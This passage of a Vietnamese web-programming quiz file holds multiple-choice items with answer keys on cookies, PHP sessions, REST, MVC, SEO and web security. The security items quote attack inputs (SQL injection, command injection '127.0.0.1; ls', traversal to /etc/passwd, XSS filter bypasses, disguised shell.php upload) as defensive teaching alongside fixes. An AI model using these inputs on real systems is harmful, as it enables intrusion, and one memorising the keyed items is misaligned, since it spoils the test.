   "lo": "L.O.2.2"
  },
  {
   "section": "7.1 HTTP Cookies & Web Storage",
   "q": "Lệnh JavaScript nào **thêm** cookie `theme=dark` sống 1 ngày?",
   "options": [
    "`document.cookie = \"theme=dark; max-age=86400; path=/\";`",
    "`document.cookie(\"theme\", \"dark\", 86400);`",
    "`cookie.set(\"theme=dark\");`",
    "`localStorage.cookie = \"theme=dark\";`"
   ],
   "key": [
    0
   ],
   "source": "Lab 04, phần 1 bài 2",
   "why": "Gán cho `document.cookie` là **thêm hoặc sửa** một cookie, không xóa các cookie khác. 86400 = 24 × 3600 giây. Xóa thì đặt `max-age=0`.",
   "lo": "L.O.2.2"
  },
  {
   "section": "7.1 HTTP Cookies & Web Storage",
   "q": "Lệnh `document.cookie = \"a=1; HttpOnly\"` có tác dụng gì?",
   "options": [
    "Tạo cookie mà JavaScript không đọc được",
    "Không tạo được cookie, vì cờ HttpOnly chỉ đặt được từ server",
    "Tạo cookie chỉ gửi qua HTTP",
    "Xóa cookie a"
   ],
   "key": [
    1
   ],
   "source": "Lab 04",
   "why": "HttpOnly nghĩa là \"JavaScript không được đụng vào\", nên chính JS cũng không tạo được. Đặt ở PHP: tham số thứ 7 của `setcookie`, hoặc `['httponly' => true]`.",
   "lo": "L.O.4.3"
  },
  {
   "section": "7.1 HTTP Cookies & Web Storage",
   "q": "IndexedDB phù hợp hơn localStorage khi nào?",
   "options": [
    "Khi chỉ lưu một lựa chọn giao diện",
    "Khi cần gửi dữ liệu lên server ở mỗi request",
    "Khi cần dữ liệu mất ngay khi đóng tab",
    "Khi cần lưu nhiều dữ liệu có cấu trúc và tìm theo chỉ mục"
   ],
   "key": [
    3
   ],
   "source": "Lab 04, phần 1 bài 3",
   "why": "• Cookie: ~4KB, tự gửi lên server.\n• localStorage: ~5MB, key–value dạng chuỗi.\n• sessionStorage: mất khi đóng tab.\n• IndexedDB: CSDL trong trình duyệt, lưu object, có index và transaction, API bất đồng bộ.",
   "lo": "L.O.1.2"
  },
  {
   "section": "7.2 PHP Sessions",
   "q": "Người dùng mở trang này lần thứ 3 trong cùng phiên. In ra số mấy?\n```php\nsession_start();\nif (!isset($_SESSION[\"n\"])) $_SESSION[\"n\"] = 1;\nelse $_SESSION[\"n\"]++;\necho $_SESSION[\"n\"];\n```",
   "options": [
    "3",
    "1",
    "2",
    "0"
   ],
   "key": [
    0
   ],
   "source": "Chương 7, slide 28",
   "why": "Lần 1 gán 1, lần 2 tăng thành 2, lần 3 thành 3. Nếu quên `session_start()` thì lần nào cũng in 1, vì `$_SESSION` không được nạp lại.",
   "lo": "L.O.2.2"
  },
  {
   "section": "7.2 PHP Sessions",
   "q": "Chỉ muốn xóa **một** biến phiên `cart`, giữ người dùng vẫn đăng nhập. Dùng gì?",
   "options": [
    "`session_destroy();`",
    "`session_unset();`",
    "`unset($_SESSION['cart']);`",
    "`unset($_SESSION);`"
   ],
   "key": [
    2
   ],
   "source": "Chương 7, slide 30",
   "why": "`session_unset` xóa mọi biến, `session_destroy` hủy cả phiên: cả hai đều làm người dùng bị đăng xuất. Tài liệu PHP cũng khuyên không `unset($_SESSION)` cả mảng.",
   "lo": "L.O.2.2"
  },
  {
   "section": "7.2 PHP Sessions",
   "q": "Đầu tệp `info.php` cần đoạn nào để chặn người chưa đăng nhập?",
   "options": [
    "`if (!isset($_SESSION['user'])) { header(\"Location: login.php\"); }`",
    "`session_start(); if (isset($_SESSION['user'])) { header(\"Location: login.php\"); exit; }`",
    "`session_start(); if (!isset($_SESSION['user'])) { header(\"Location: login.php\"); exit; }`",
    "`session_destroy(); header(\"Location: login.php\");`"
   ],
   "key": [
    2
   ],
   "source": "Lab 04, phần 1 bài 4",
   "why": "Đủ ba ý: `session_start()` trước, kiểm tra **chưa** có, và `exit` sau `header`. Thiếu `exit` thì phần còn lại của trang vẫn chạy và gửi về.",
   "lo": "L.O.2.2"
  },
  {
   "section": "7.2 PHP Sessions",
   "q": "Tính năng \"ghi nhớ đăng nhập\" nên lưu gì trong cookie?",
   "options": [
    "Một token ngẫu nhiên, server lưu bản băm của token kèm hạn dùng",
    "Tên đăng nhập và mật khẩu",
    "Mật khẩu đã băm MD5",
    "Chỉ `user_id`"
   ],
   "key": [
    0
   ],
   "source": "Lab 04 – remember me",
   "why": "`user_id` thì ai cũng sửa được thành số khác. Token ngẫu nhiên dài (`bin2hex(random_bytes(32))`) không đoán được, và server hủy được khi đăng xuất.",
   "lo": "L.O.4.3"
  },
  {
   "section": "7.2 PHP Sessions",
   "q": "Ưu điểm chính của session so với cookie là gì?",
   "options": [
    "Không tốn tài nguyên server",
    "Tồn tại vĩnh viễn trên máy người dùng",
    "Đọc được bằng JavaScript",
    "Dữ liệu nằm trên server nên người dùng không sửa trực tiếp được"
   ],
   "key": [
    3
   ],
   "source": "Lab 04, phần 1 bài 1",
   "why": "**Session:** an toàn hơn, chứa nhiều hơn, nhưng tốn tài nguyên server và mất khi hết phiên.\n**Cookie:** nhẹ cho server, sống lâu, nhưng nhỏ (~4KB) và người dùng xem, sửa được.",
   "lo": "L.O.2.2"
  },
  {
   "section": "7.3 Web Services, RESTful API & JSON",
   "q": "Theo bài giảng, đặc điểm nào **không** phải của web service?",
   "options": [
    "Dùng HTTP làm giao tiếp",
    "Bắt buộc có giao diện HTML cho người dùng",
    "Dữ liệu truyền dạng XML hoặc JSON",
    "Chủ yếu cho máy giao tiếp với máy"
   ],
   "key": [
    1
   ],
   "source": "Chương 8 – Web Services",
   "why": "Web service trả **dữ liệu** để chương trình khác dùng, không cần giao diện. Một API có thể phục vụ cả web lẫn ứng dụng điện thoại.",
   "lo": "L.O.1.1"
  },
  {
   "section": "7.3 Web Services, RESTful API & JSON",
   "q": "Theo REST, xóa sản phẩm số 5 thì gọi thế nào?",
   "options": [
    "`GET /products/delete?id=5`",
    "`POST /deleteProduct/5`",
    "`DELETE /products/5`",
    "`REMOVE /products/5`"
   ],
   "key": [
    2
   ],
   "source": "Lab 04, phần 2",
   "why": "REST: **URL là danh từ** (tài nguyên), **phương thức là động từ**.\n• `GET /products` danh sách\n• `GET /products/5` chi tiết\n• `POST /products` thêm\n• `PUT /products/5` sửa\n• `DELETE /products/5` xóa",
   "lo": "L.O.1.1"
  },
  {
   "section": "7.3 Web Services, RESTful API & JSON",
   "q": "So sánh nào giữa SOAP và REST là đúng?",
   "options": [
    "SOAP bọc dữ liệu bằng XML và nặng hơn; REST nhẹ hơn và dùng các phương thức HTTP",
    "SOAP chỉ dùng JSON; REST chỉ dùng XML",
    "REST nặng hơn vì luôn cần XML",
    "SOAP không thể định nghĩa thêm phương thức"
   ],
   "key": [
    0
   ],
   "source": "Chương 8; Lab 04, phần 2 bài 1",
   "why": "Theo slide: SOAP là lớp vỏ XML, định nghĩa được phương thức bất kỳ, nhiều overhead. REST nhẹ, chỉ dùng các phương thức HTTP; trả JSON hoặc XML đều được.",
   "lo": "L.O.1.1"
  },
  {
   "section": "7.3 Web Services, RESTful API & JSON",
   "q": "API PHP trả danh sách dạng JSON. Đoạn nào đúng?",
   "options": [
    "`header(\"Content-Type: application/json\"); print_r($ds);`",
    "`echo json_decode($ds);`",
    "`return $ds;`",
    "`header(\"Content-Type: application/json\"); echo json_encode($ds);`"
   ],
   "key": [
    3
   ],
   "source": "Lab 04, phần 2",
   "why": "`json_encode` đổi mảng thành chuỗi JSON. `print_r` in dạng `Array ( ... )`, JS không đọc được. Header phải gọi trước `echo`.",
   "lo": "L.O.2.1"
  },
  {
   "section": "7.3 Web Services, RESTful API & JSON",
   "q": "`json_encode([\"a\" => 1, \"b\" => 2])` và `json_encode([1, 2])` cho ra gì?",
   "options": [
    "`[\"a\":1,\"b\":2]` và `{1,2}`",
    "`{\"a\":1,\"b\":2}` và `[1,2]`",
    "`{\"a\":1,\"b\":2}` và `{\"0\":1,\"1\":2}`",
    "`a=1&b=2` và `1,2`"
   ],
   "key": [
    1
   ],
   "source": "JSON trong PHP",
   "why": "Mảng **kết hợp** thành object `{}`. Mảng **chỉ số liên tục từ 0** thành mảng `[]`.",
   "lo": "L.O.2.1"
  },
  {
   "section": "7.3 Web Services, RESTful API & JSON",
   "q": "`$o = json_decode('{\"name\":\"Bút\"}');` lấy tên thế nào?",
   "options": [
    "`$o[\"name\"]`",
    "`$o->name`",
    "`$o.name`",
    "`$o::name`"
   ],
   "key": [
    1
   ],
   "source": "JSON trong PHP",
   "why": "Mặc định `json_decode` trả về **object**. Thêm tham số `true` thì trả về mảng kết hợp, khi đó dùng `$o[\"name\"]`.",
   "lo": "L.O.2.1"
  },
  {
   "section": "7.3 Web Services, RESTful API & JSON",
   "q": "API nhận tên sản phẩm chỉ có 2 ký tự (quy định 5–40). Nên trả mã nào?",
   "options": [
    "200 kèm danh sách rỗng",
    "404",
    "500",
    "400 (hoặc 422) kèm thông báo lỗi"
   ],
   "key": [
    3
   ],
   "source": "Lab 04, phần 2",
   "why": "Lỗi do **client** gửi sai nên là nhóm 4xx. PHP: `http_response_code(400);`. Mã 500 dành cho lỗi của server.",
   "lo": "L.O.1.1"
  },
  {
   "section": "7.3 Web Services, RESTful API & JSON",
   "q": "Postman dùng để làm gì?",
   "options": [
    "Thiết kế giao diện trang web",
    "Quản lý bảng trong MySQL",
    "Gửi request với phương thức, tham số tùy ý và xem status, header, body trả về",
    "Kiểm tra lỗi cú pháp HTML"
   ],
   "key": [
    2
   ],
   "source": "Lab 04, phần 2",
   "why": "Trình duyệt chỉ gõ được GET trên thanh địa chỉ. Postman thử được cả POST, PUT, DELETE khi chưa có giao diện.",
   "lo": "L.O.4.2"
  },
  {
   "section": "8.1 Kiến trúc PHP MVC & URL Rewrite",
   "q": "Trong ví dụ `index.php?book=Moonwalker` của bài giảng, thành phần nào quyết định gọi `getBook()` rồi nạp `viewbook.php`?",
   "options": [
    "Controller",
    "Model",
    "View",
    "Trình duyệt"
   ],
   "key": [
    0
   ],
   "source": "PHP – MVC",
   "why": "Luồng: `index.php` → **Controller** đọc `$_GET['book']` → gọi **Model** lấy sách → nạp **View** để hiển thị. View chỉ `echo`, Model chỉ lo dữ liệu.",
   "lo": "L.O.2.3"
  },
  {
   "section": "8.1 Kiến trúc PHP MVC & URL Rewrite",
   "q": "Tách theo MVC mang lại lợi ích nào rõ nhất?",
   "options": [
    "Trang không cần cơ sở dữ liệu nữa",
    "Mã PHP chạy trong trình duyệt",
    "Không còn lỗi bảo mật",
    "Đổi giao diện mà không phải sửa phần truy vấn dữ liệu"
   ],
   "key": [
    3
   ],
   "source": "PHP – MVC",
   "why": "Mỗi phần có một trách nhiệm nên dễ bảo trì, chia việc trong nhóm, kiểm thử và dùng lại. Đề HK251 câu 33 hỏi phần này dạng tự luận.",
   "lo": "L.O.2.3"
  },
  {
   "section": "8.1 Kiến trúc PHP MVC & URL Rewrite",
   "q": "`RewriteRule ^products/cat([0-9]+)/$ product.php?cat=$1` thì `/products/cat7/` chạy tệp nào?",
   "options": [
    "`product.php?cat=7`",
    "`products/cat7/index.php`",
    "`product.php?cat=$1`",
    "`cat7.php`"
   ],
   "key": [
    0
   ],
   "source": "PHP – MVC, Rewrite",
   "why": "`([0-9]+)` bắt lấy số 7, `$1` là phần bắt được thứ nhất. Người dùng thấy URL đẹp, server vẫn chạy tệp thật.",
   "lo": "L.O.2.3"
  },
  {
   "section": "8.1 Kiến trúc PHP MVC & URL Rewrite",
   "q": "`Options -Indexes` trong `.htaccess` có tác dụng gì?",
   "options": [
    "Xóa tệp index.php",
    "Không cho liệt kê tệp khi thư mục không có trang index",
    "Không cho Google lập chỉ mục",
    "Tắt chỉ mục của MySQL"
   ],
   "key": [
    1
   ],
   "source": "Lab 01 – .htaccess",
   "why": "Không có dòng này, mở `site.com/uploads/` có thể thấy toàn bộ tệp. Chặn Google là việc của `robots.txt` hoặc thẻ `noindex`.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "Theo bài giảng, quy tắc nào về thẻ tiêu đề là đúng?",
   "options": [
    "Nên dùng nhiều `<h1>` để tăng thứ hạng",
    "Có thể nhảy từ `<h2>` thẳng xuống `<h4>`",
    "Mỗi trang chỉ nên có một `<h1>`, chứa từ khóa chính",
    "`<h1>` nên giống hệt thẻ `<title>`"
   ],
   "key": [
    2
   ],
   "source": "SEO – Header Tags",
   "why": "Theo slide: chỉ một h1, là tiêu đề đầu tiên, **tương tự nhưng không trùng** title, và không nhảy cấp. Các thẻ h2–h6 dùng nhiều lần được.",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "URL nào thân thiện SEO nhất?",
   "options": [
    "`example.com/san-pham/dau-doc-the`",
    "`example.com/?p=578544`",
    "`example.com/index.php?cat=3&id=9`",
    "`example.com/SP_0001_final2.php`"
   ],
   "key": [
    0
   ],
   "source": "SEO – URL",
   "why": "URL nên ngắn, dễ đọc, chứa từ khóa, dùng dấu gạch nối. Làm bằng `mod_rewrite`.",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "Việc nào thuộc **off-page** SEO?",
   "options": [
    "Thêm `alt` cho hình ảnh",
    "Sửa thẻ `<title>`",
    "Tạo `sitemap.xml`",
    "Có website uy tín khác đặt liên kết về trang của mình"
   ],
   "key": [
    3
   ],
   "source": "SEO – Off-page",
   "why": "**On-page** là việc làm **trên trang của mình**: title, meta, heading, URL, ảnh, nội dung. **Off-page** là uy tín từ bên ngoài: backlink, mạng xã hội, thông cáo báo chí.",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "Cách xây dựng liên kết nào bị xem là **sai** (black-hat)?",
   "options": [
    "Làm infographic hữu ích để người khác dẫn nguồn",
    "Viết nội dung độc đáo, đúng nhu cầu",
    "Mua số lượng lớn liên kết",
    "Chia sẻ bài trên mạng xã hội"
   ],
   "key": [
    2
   ],
   "source": "SEO – xây dựng liên kết",
   "why": "Slide liệt kê cách sai: spam, mua hàng loạt liên kết, đăng bài kém chất lượng, dùng lại một bài nhiều lần. Google có thể phạt (Penguin nhắm vào liên kết xấu, Panda nhắm vào nội dung kém).",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "Vì sao không nên thu nhỏ ảnh lớn bằng `width`, `height` trong HTML?",
   "options": [
    "Ảnh sẽ mất thuộc tính `alt`",
    "Trình duyệt vẫn tải ảnh gốc nặng, trang chậm",
    "Google sẽ xóa ảnh",
    "HTML không cho đặt `width` nhỏ hơn ảnh gốc"
   ],
   "key": [
    1
   ],
   "source": "SEO – hình ảnh",
   "why": "Nên tạo tệp ảnh đúng kích thước. Bốn việc với ảnh: ảnh liên quan, tên tệp có từ khóa, có `alt`, đúng kích thước.",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "PageRank là gì?",
   "options": [
    "Thang điểm Google dùng để đánh giá mức quan trọng của một trang web",
    "Tốc độ tải của trang",
    "Số lượt truy cập mỗi ngày",
    "Thứ tự các trang trong sitemap"
   ],
   "key": [
    0
   ],
   "source": "SEO – PageRank",
   "why": "Ý tưởng: trang được **nhiều trang quan trọng liên kết tới** thì quan trọng. Theo slide, thang điểm từ 1 đến 10 và theo logarit.",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Reflected XSS khác Stored XSS ở điểm nào?",
   "options": [
    "Mã độc được lưu trong CSDL và chạy với mọi người xem",
    "Mã độc chạy trên server",
    "Mã độc nằm trong liên kết hoặc request, không lưu trên server",
    "Mã độc chỉ chạy khi nạn nhân là quản trị viên"
   ],
   "key": [
    2
   ],
   "source": "Lab 05 – Reflected XSS",
   "why": "• **Reflected:** nạn nhân phải bấm liên kết có mã độc.\n• **Stored:** mã nằm sẵn trong CSDL, ai mở trang cũng dính, nên nguy hiểm hơn.\nCách sửa chung: `htmlspecialchars` khi **in ra**.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Đoạn DVWA mức low: `echo '<pre>Hello ' . $_GET['name'] . '</pre>';`. Sửa thế nào là đúng nhất?",
   "options": [
    "`echo '<pre>Hello ' . str_replace('<script>', '', $_GET['name']) . '</pre>';`",
    "`echo '<pre>Hello ' . $_POST['name'] . '</pre>';`",
    "`echo '<pre>Hello ' . md5($_GET['name']) . '</pre>';`",
    "`echo '<pre>Hello ' . htmlspecialchars($_GET['name'], ENT_QUOTES) . '</pre>';`"
   ],
   "key": [
    3
   ],
   "source": "Lab 05 – XSS",
   "why": "Xóa chuỗi `<script>` (mức medium) dễ bị lách: viết `<ScRiPt>`, `<scr<script>ipt>` hoặc `<img onerror=...>`. `htmlspecialchars` đổi `<` thành `&lt;` nên trình duyệt chỉ hiện chữ.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Với truy vấn `... WHERE user_id = '$id'`, nhập `' OR '1'='1` thì điều kiện thành gì?",
   "options": [
    "`user_id = 'OR 1=1'`, không khớp dòng nào",
    "`user_id = '' OR '1'='1'`, đúng với mọi dòng",
    "Lỗi cú pháp vì thừa dấu nháy",
    "`user_id = 1`, chỉ khớp dòng đầu"
   ],
   "key": [
    1
   ],
   "source": "Lab 05 – SQL Injection",
   "why": "Dấu `'` người dùng nhập **đóng** chuỗi, phần sau thành mã SQL. Dấu nháy còn lại của câu gốc đóng `'1'`. Cách phòng: prepared statement.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "SQL Injection \"blind\" nghĩa là gì?",
   "options": [
    "Trang không hiện dữ liệu hay lỗi SQL, kẻ tấn công suy ra qua phản hồi đúng/sai hoặc thời gian trả lời",
    "Kẻ tấn công không biết tên miền",
    "Câu SQL bị mã hóa",
    "Tấn công vào người dùng khiếm thị"
   ],
   "key": [
    0
   ],
   "source": "Lab 05 – Blind SQLi",
   "why": "Ẩn thông báo lỗi là cần thiết nhưng **không đủ** để chống SQL Injection. Vẫn phải dùng prepared statement.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Trang chạy `shell_exec('ping ' . $_POST['ip'])`. Cách sửa nào tốt nhất?",
   "options": [
    "Chuyển từ POST sang GET",
    "Chỉ nhận chuỗi đúng dạng IP bằng `filter_var($ip, FILTER_VALIDATE_IP)`",
    "Dùng `htmlspecialchars($ip)`",
    "Kiểm tra bằng JavaScript trước khi gửi"
   ],
   "key": [
    1
   ],
   "source": "Lab 05 – Command Execution",
   "why": "Nhập `127.0.0.1; ls` sẽ chạy thêm lệnh `ls` trên server. Nên dùng **whitelist** (chỉ nhận cái hợp lệ), và thêm `escapeshellarg()`. `htmlspecialchars` chống XSS, không chống chèn lệnh.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "`include($_GET['page']);` nguy hiểm vì sao, và sửa thế nào?",
   "options": [
    "Trang tải chậm; đổi sang `require`",
    "Người dùng thấy mã nguồn; đổi sang POST",
    "Kẻ tấn công nạp được tệp tùy ý; chỉ cho phép các tên trang trong danh sách cho trước",
    "Không nguy hiểm vì `include` chỉ báo warning"
   ],
   "key": [
    2
   ],
   "source": "Lab 05 – File Inclusion",
   "why": "Ví dụ `?page=../../../../etc/passwd`. Cách sửa:\n```php\n$ok = [\"home\", \"about\"];\n$p = $_GET[\"page\"] ?? \"home\";\ninclude in_array($p, $ok, true) ? \"$p.php\" : \"404.php\";\n```",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Biện pháp nào chống dò mật khẩu hiệu quả nhất trong các cách sau?",
   "options": [
    "Ẩn trang đăng nhập khỏi sitemap",
    "Dùng GET thay cho POST",
    "Đổi màu nút đăng nhập",
    "Khóa tạm hoặc chờ lâu dần sau vài lần đăng nhập sai"
   ],
   "key": [
    3
   ],
   "source": "Lab 05 – Brute Force",
   "why": "Brute force cần thử rất nhiều lần nên phải **giới hạn số lần thử**. Thêm: CAPTCHA, xác thực hai lớp, mật khẩu mạnh. Thông báo lỗi nên chung chung: \"Sai tên hoặc mật khẩu\".",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Form đổi mật khẩu cần thêm gì để chống CSRF?",
   "options": [
    "Thuộc tính `required` ở ô mật khẩu",
    "Đổi từ POST sang GET",
    "Một token ngẫu nhiên lưu trong session, gửi kèm form và so lại ở server",
    "Mã hóa cookie bằng Base64"
   ],
   "key": [
    2
   ],
   "source": "Lab 05 – CSRF",
   "why": "Trang giả mạo gửi được request kèm cookie của nạn nhân, nhưng **không biết token**. So sánh bằng `hash_equals($_SESSION['csrf'], $_POST['csrf'])`. Nên yêu cầu nhập lại mật khẩu cũ.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Bốn mức bảo mật của DVWA từ yếu đến mạnh là gì?",
   "options": [
    "Low, Medium, High, Impossible",
    "Easy, Normal, Hard, Extreme",
    "Low, High, Medium, Impossible",
    "Basic, Medium, High, Ultra"
   ],
   "key": [
    0
   ],
   "source": "Lab 05 – DVWA",
   "why": "Mức **Impossible** là mã đã viết an toàn, dùng để tham khảo cách sửa. DVWA chỉ cài trên máy của mình để thực hành hợp pháp.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Trang chỉ kiểm tra `$_FILES['f']['type'] == 'image/jpeg'`. Vì sao chưa an toàn?",
   "options": [
    "Vì `type` luôn rỗng",
    "Vì PHP không đọc được ảnh JPEG",
    "Vì thiếu `method=\"GET\"`",
    "`type` do trình duyệt gửi lên nên giả mạo được"
   ],
   "key": [
    3
   ],
   "source": "Lab 05 – Upload",
   "why": "Kẻ tấn công gửi `shell.php` kèm `Content-Type: image/jpeg`. Phải kiểm tra **nội dung** (`getimagesize`, `finfo`), giới hạn đuôi tệp, đổi tên ngẫu nhiên và không cho chạy PHP trong thư mục upload.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Kiểm tra đăng nhập với mật khẩu lưu bằng `password_hash()` thế nào?",
   "options": [
    "`password_hash($_POST['pw'], PASSWORD_DEFAULT) == $row['password']`",
    "`password_verify($_POST['pw'], $row['password'])`",
    "`md5($_POST['pw']) == $row['password']`",
    "`$_POST['pw'] == $row['password']`"
   ],
   "key": [
    1
   ],
   "source": "Bảo mật mật khẩu",
   "why": "`password_hash` tạo **muối ngẫu nhiên** nên mỗi lần ra chuỗi khác nhau, không so bằng `==` được. `password_verify` lấy muối trong chuỗi đã lưu để so.",
   "lo": "L.O.4.3"
  },
  {
   "section": "9.1 Lab 01–02: HTML, CSS, JavaScript",
   "q": "Với XAMPP, đặt trang web vào thư mục nào để mở bằng `http://localhost/`?",
   "options": [
    "`mysql`",
    "`phpMyAdmin`",
    "`apache/logs`",
    "`htdocs`"
   ],
   "key": [
    3
   ],
   "source": "Lab 01, phần 1",
   "why": "Ví dụ `C:\\xampp\\htdocs\\lab01\\index.html` mở ở `http://localhost/lab01/index.html`. Mở tệp `.php` bằng cách nhấp đúp thì PHP **không chạy**.",
   "lo": "L.O.4.1"
  },
  {
   "section": "9.1 Lab 01–02: HTML, CSS, JavaScript",
   "q": "Phím nào mở công cụ dành cho lập trình viên để xem CSS và gỡ lỗi JavaScript?",
   "options": [
    "F12",
    "F5",
    "F11",
    "Ctrl + S"
   ],
   "key": [
    0
   ],
   "source": "Lab 01, phần 2",
   "why": "Tab Elements xem HTML/CSS, Console xem lỗi JS, Network xem request, Application xem cookie và storage.",
   "lo": "L.O.4.2"
  },
  {
   "section": "9.1 Lab 01–02: HTML, CSS, JavaScript",
   "q": "Người dùng bấm Enter trong ô nhập để thêm công việc. Điều kiện nào đúng trong sự kiện `keydown`?",
   "options": [
    "`if (e.enter === true)`",
    "`if (e.value === \"Enter\")`",
    "`if (e.key === \"Enter\")`",
    "`if (e.type === 13)`"
   ],
   "key": [
    2
   ],
   "source": "Lab 02, phần 2 bài 1",
   "why": "`e.key` là tên phím. Mã cũ dùng `e.keyCode === 13`. Nếu ô nằm trong form, Enter sẽ gửi form, nên bắt sự kiện `submit` và gọi `preventDefault()`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "9.1 Lab 01–02: HTML, CSS, JavaScript",
   "q": "Sau khi thêm công việc, đoạn nào làm ô nhập trống và sẵn sàng gõ tiếp?",
   "options": [
    "`input.remove(); input.blur();`",
    "`input.value = \"\"; input.focus();`",
    "`input.innerHTML = \"\"; input.click();`",
    "`input.reset();`"
   ],
   "key": [
    1
   ],
   "source": "Lab 02, phần 2 bài 1",
   "why": "Ô nhập dùng `.value`, không dùng `innerHTML`. `reset()` là phương thức của **form**, không phải của ô nhập.",
   "lo": "L.O.1.2"
  },
  {
   "section": "9.1 Lab 01–02: HTML, CSS, JavaScript",
   "q": "Máy tính cần xử lý riêng trường hợp nào của phép chia trong JavaScript?",
   "options": [
    "Số bị chia bằng 0, vì JavaScript báo lỗi",
    "Số chia bằng 0, vì kết quả là `Infinity` hoặc `NaN` chứ không báo lỗi",
    "Hai số bằng nhau",
    "Số chia âm"
   ],
   "key": [
    1
   ],
   "source": "Lab 02, phần 2 bài 2",
   "why": "Trong JS, `5 / 0` = `Infinity`, `0 / 0` = `NaN`. Trong **PHP 8**, chia cho 0 gây `DivisionByZeroError`. Cả hai đều nên kiểm tra trước.",
   "lo": "L.O.4.2"
  },
  {
   "section": "9.1 Lab 01–02: HTML, CSS, JavaScript",
   "q": "Kiểm tra radio giới tính đã được chọn hay chưa bằng cách nào?",
   "options": [
    "`document.querySelector('input[name=\"gender\"]:checked') !== null`",
    "`document.getElementById(\"gender\").value !== \"\"`",
    "`document.querySelector('input[name=\"gender\"]').value`",
    "`document.getElementsByName(\"gender\").checked`"
   ],
   "key": [
    0
   ],
   "source": "Lab 02, phần 2 bài 3",
   "why": "`:checked` tìm đúng nút đang chọn; không có thì trả về `null`. Phương án thứ ba luôn lấy nút **đầu tiên**, dù chưa chọn. Phương án cuối gọi trên danh sách.",
   "lo": "L.O.1.2"
  },
  {
   "section": "9.1 Lab 01–02: HTML, CSS, JavaScript",
   "q": "Yêu cầu Lab ghi \"không sử dụng validator có sẵn trong HTML5\". Thuộc tính nào của form tắt chúng?",
   "options": [
    "`disabled`",
    "`autocomplete=\"off\"`",
    "`readonly`",
    "`novalidate`"
   ],
   "key": [
    3
   ],
   "source": "Lab 02, phần 2 bài 3",
   "why": "`<form novalidate>` bỏ qua `required`, `pattern`, `type=\"email\"` để JS tự kiểm tra và hiện thông báo.",
   "lo": "L.O.1.2"
  },
  {
   "section": "9.2 Lab 03–04: PHP, MySQL, AJAX, Web service",
   "q": "Vì sao sau khi xử lý POST thêm công việc nên gọi `header(\"Location: index.php\"); exit;`?",
   "options": [
    "Để xóa tệp `tasks.txt`",
    "Để đổi POST thành PUT",
    "Để F5 không gửi lại form và thêm trùng",
    "Vì PHP bắt buộc"
   ],
   "key": [
    2
   ],
   "source": "Lab 03, phần 1 bài 5",
   "why": "Mẫu **Post/Redirect/Get**: sau POST thì chuyển hướng sang GET. Nếu không, F5 sẽ hỏi gửi lại form và dữ liệu bị thêm lần nữa.",
   "lo": "L.O.2.1"
  },
  {
   "section": "9.2 Lab 03–04: PHP, MySQL, AJAX, Web service",
   "q": "`list.php` liên kết tới `detail.php?id=5`. Trong `detail.php`, lấy id an toàn thế nào?",
   "options": [
    "`$id = $_POST['id'];` rồi ghép vào câu SQL",
    "`$id = $_GET['id'];` rồi ghép vào câu SQL",
    "`$id = (int)($_GET['id'] ?? 0);` rồi dùng prepared statement",
    "`$id = $_SESSION['id'];`"
   ],
   "key": [
    2
   ],
   "source": "Lab 03, phần 2 bài 2",
   "why": "Tham số trên URL là GET. Ép `(int)` biến mọi thứ lạ thành số. Không tìm thấy sản phẩm thì báo 404.",
   "lo": "L.O.3.3"
  },
  {
   "section": "9.2 Lab 03–04: PHP, MySQL, AJAX, Web service",
   "q": "Mỗi trang 10 dòng, đang ở trang `$p`. `OFFSET` bằng bao nhiêu?",
   "options": [
    "`($p - 1) * 10`",
    "`$p * 10`",
    "`$p + 10`",
    "`($p + 1) * 10`"
   ],
   "key": [
    0
   ],
   "source": "Lab 03, phần 2 bài 3a",
   "why": "Trang 1 bỏ qua 0 dòng, trang 2 bỏ qua 10 dòng. Số trang = `ceil($tong / 10)`.\nCâu SQL: `SELECT * FROM products LIMIT 10 OFFSET 20` là trang 3.",
   "lo": "L.O.3.2"
  },
  {
   "section": "9.2 Lab 03–04: PHP, MySQL, AJAX, Web service",
   "q": "Dữ liệu sản phẩm nào hợp lệ theo quy định (name 5–40 ký tự, price số thực, image ≤ 255 ký tự)?",
   "options": [
    "name = \"Bút\", price = \"5000\", image = \"but.jpg\"",
    "name = \"Chuột không dây\", price = \"150000.5\", image = \"chuot.jpg\"",
    "name = \"Bàn phím cơ\", price = \"năm trăm\", image = \"bp.jpg\"",
    "name = \"\", price = \"100\", image = \"\""
   ],
   "key": [
    1
   ],
   "source": "Lab 03, phần 2 bài 3b",
   "why": "\"Bút\" chỉ có 3 ký tự, dưới 5. \"năm trăm\" không phải số: kiểm tra bằng `is_numeric($price)`. Tên rỗng cũng không đủ độ dài.",
   "lo": "L.O.3.3"
  },
  {
   "section": "9.2 Lab 03–04: PHP, MySQL, AJAX, Web service",
